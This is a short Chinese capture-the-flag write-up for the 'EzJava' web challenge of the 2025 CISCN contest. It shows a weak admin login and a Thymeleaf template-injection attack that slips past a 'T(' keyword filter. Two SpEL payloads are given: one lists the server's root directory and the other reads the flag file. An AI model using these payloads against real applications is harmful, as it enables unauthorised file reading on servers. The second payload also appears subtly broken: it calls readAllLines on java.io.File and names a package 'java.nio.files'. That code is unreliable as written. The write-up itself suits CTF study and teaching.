---
赛事: 第十九届全国大学生信息安全竞赛（创新实践能力赛）暨第三届“长城杯”网数智安全大赛（防护赛）
年份: 2025
阶段: 初赛（2025-12-28 线上）
题目: EzJava
方向: Web安全
来源: c1oudfl0w0.github.io https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/
抓取时间: 2026-12-13
完整度: 完整
---

# EzJava Web安全 Writeup

## 题面

> 公告管理系统近期开发测试，为保证测试环境安全，已把常用系统命令全部清除，请尝试读取根目录的敏感文件。（本题下发后，请通过http访问相应的ip和port，例如 nc ip port ，改为http://ip:port/ ）

## 公开题解

### 来源：c1oudfl0w0.github.io

> 原文：https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/

# EzJava

题目描述说删除了所有的系统命令，需要读取敏感文件

弱口令 admin:admin123 直接登进去，有一个模板渲染预览的功能，一眼 thymeleaf 控制模版内容

测试了下发现有如下检测替换：

`T(` 换成 NoNo
`new` 换成 Wow
`flag` 换成 Xxxx

直接用空格绕过第一个检测，先尝试列出目录

```java
<p th:text="${T (java.util.Arrays).toString(T (java.io.File).listRoots()[0].list())}"></p>
```

可知 flag 在 /flag\_y0u\_d0nt\_kn0w

然后通过索引读取内容：

```java
<p th:text="${T (java.io.File).readAllLines(T (java.nio.files.Paths).get('/'.concat(T (java.io.File).listRoots()[0].list()[19]))).get(0)}"></p>
```

---

